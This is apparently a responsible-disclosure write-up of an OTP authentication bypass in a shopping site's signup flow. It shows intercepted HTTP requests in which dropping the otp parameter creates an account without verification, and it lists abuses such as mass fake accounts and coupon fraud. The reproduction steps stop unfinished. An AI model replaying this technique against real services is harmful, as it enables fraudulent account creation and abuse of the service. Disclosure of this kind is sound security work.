Identified a critical OTP authentication bypass vulnerability that allowed access to protected user functionality without successful OTP verification. The issue could potentially lead to unauthorized account access and compromise user security. The vulnerability was reported responsibly to the affected organization, and no sensitive user data was accessed or exposed during testing.

Category: Authentication Bypass
Severity: Critical
Status: Responsibly Disclosed 
 THE VULNERABILITY:
      During the Shoppersshop signup flow, after entering email and phone number, the system sends an OTP to verify. That’s standard.

But while playing with Burp Suite, I noticed something odd. The OTP verification request looked like this:
           Host: login.shoppershop.com
           Content-Type: application/x-www-form-urlencoded

           otp=1234&user_login=9xxxxxxxxx&csrf_test_name=1ab2c34d5exyz123451ab2c3 
           Out of curiosity, I removed the entire otp=1234 parameter and forwarded the request:

           POST /user/signup/verifyotp HTTP/2
           Host: login.shoppershop.com
           Content-Type: application/x-www-form-urlencoded

            user_login=9xxxxxxxxx&csrf_test_name=1ab2c34d5exyz123451ab2c3
👉 And boom… the account got created successfully without OTP verification. 

⚠️ What It Could Do
Attackers could:

1.Mass-create fake accounts without valid phone numbers.
2.Abuse referral programs, coupons, or promotions.
3.Flood the system with bots/spam users.

Impact: High (P2) 🔥 

Steps to Reproduce (PoC)
1. Register with a valid phone number + otp on shoppershop.
2. Intercept the OTP verification request in Burpsuite

4. 

